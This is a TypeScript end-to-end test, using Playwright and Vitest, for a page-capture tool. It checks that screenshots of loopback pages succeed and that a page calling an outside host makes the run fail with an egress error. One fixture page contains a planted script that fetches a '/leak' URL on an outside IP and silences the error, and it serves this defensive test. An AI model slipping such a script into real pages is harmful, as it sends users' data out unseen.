/**
 * T-908 criterion 3 for layer L3: a planted call to an outside host fails the capture. Needs Chromium, so
 * it runs in the e2e project (the job that installs Playwright browsers), not in unit tests.
 */
import { mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { chromium, type Browser } from 'playwright';
import { afterAll, beforeAll, describe, expect, it } from 'vitest';
import { capture, EgressError } from './capture.js';
import { startStaticServer, type StaticServer } from './static-server.js';

describe('capture (T-908 L3)', () => {
  let dir: string;
  let site: StaticServer;
  let browser: Browser;

  beforeAll(async () => {
    dir = mkdtempSync(join(tmpdir(), 'capture-test-'));
    writeFileSync(join(dir, 'index.html'), '<p data-testid="ready">hi</p>');
    writeFileSync(
      join(dir, 'planted.html'),
      '<p data-testid="ready">hi</p><script>fetch("https://198.51.100.7/leak").catch(() => {})</script>',
    );
    site = await startStaticServer(dir);
    browser = await chromium.launch();
  });
  afterAll(async () => {
    await browser.close();
    await site.close();
    rmSync(dir, { recursive: true, force: true });
  });

  const shot = (path: string, file: string) => ({
    url: `${site.origin}${path}`,
    ready: 'ready',
    width: 390,
    height: 844,
    scheme: 'light' as const,
    file,
  });

  it('photographs a page on loopback', async () => {
    const file = join(dir, 'ok.png');
    await capture(browser, shot('/', file));
    expect(readFileSync(file).subarray(1, 4).toString()).toBe('PNG');
  });

  it('fails the run when a page calls a host outside loopback, even if it swallows the error', async () => {
    await expect(capture(browser, shot('/planted.html', join(dir, 'p.png')))).rejects.toThrow(
      EgressError,
    );
  });
});
